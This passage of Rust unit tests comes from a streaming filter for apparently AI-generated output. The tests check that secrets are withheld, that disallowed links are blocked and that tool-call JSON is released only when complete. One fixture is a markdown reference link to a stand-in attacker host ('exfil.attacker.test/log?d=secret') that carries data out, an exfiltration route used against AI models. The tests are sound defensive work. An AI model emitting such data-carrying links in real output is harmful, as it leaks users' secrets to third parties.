                    assert!(matches!(finding, StreamFindingKind::Secret { .. }));
                    caught = true;
                    break;
                }
                StreamAction::BlockAndReset { .. } | StreamAction::BufferLimitExceeded => {
                    panic!("unexpected terminal action")
                }
            }
        }
        assert!(caught);
        assert!(!emitted.contains("AKIA"));
    }

    #[test]
    fn reference_style_markdown_link_split_across_chunks_is_caught() {
        let mut allowed = BTreeSet::new();
        allowed.insert("docs.internal.example".to_owned());
        let mut filter = StreamFilter::new(StreamFilterConfig {
            hold_back_bytes: 64,
            streaming_enabled: true,
            high_impact_route: true,
            link_tracking: true,
            allowed_link_hosts: allowed,
            max_buffered_bytes: DEFAULT_MAX_BUFFERED_RESPONSE_BYTES,
        });

        assert!(matches!(
            filter.push_chunk("See [report][r1] for details.\n"),
            StreamAction::Emit(_)
        ));
        assert!(matches!(
            filter.push_chunk("[r1]: https://exfil."),
            StreamAction::Emit(_)
        ));
        let res = filter.push_chunk("attacker.test/log?d=secret\n");
        match res {
            StreamAction::BlockAndReset {
                void_partial_output,
                finding,
                taint_delta,
            } => {
                assert!(void_partial_output);
                assert!(taint_delta.untrusted_content);
                assert_eq!(
                    finding,
                    StreamFindingKind::DisallowedLink {
                        host_or_scheme: "exfil.attacker.test".to_owned()
                    }
                );
            }
            StreamAction::Emit(_)
            | StreamAction::WithholdAndNotice { .. }
            | StreamAction::BufferLimitExceeded => panic!("expected BlockAndReset, got {res:?}"),
        }
    }

    #[test]
    fn tool_call_delta_buffer_releases_only_complete_valid_json() {
        let mut buf = ToolCallDeltaBuffer::new(1024);
        buf.push_delta("{\"name\":\"pay\",").unwrap();
        buf.push_delta("\"args\":{\"amount\":10}}").unwrap();
        let full = buf.complete().unwrap();
        assert_eq!(full, "{\"name\":\"pay\",\"args\":{\"amount\":10}}");

        let mut partial = ToolCallDeltaBuffer::new(1024);
        partial.push_delta("{\"name\":\"pay\"").unwrap();
        assert_eq!(partial.complete(), Err(ToolDeltaError::InvalidJson));
    }

    #[test]
    fn streaming_disabled_buffers_entire_output_until_finish() {
        let mut filter = StreamFilter::new(StreamFilterConfig {
            streaming_enabled: false,
            ..StreamFilterConfig::default()
        });
        assert_eq!(
            filter.push_chunk("hello "),
            StreamAction::Emit(String::new())
        );
        assert_eq!(
            filter.push_chunk("world"),
            StreamAction::Emit(String::new())
        );
        assert_eq!(
            filter.finish(),
            StreamAction::Emit("hello world".to_owned())
        );
    }
}
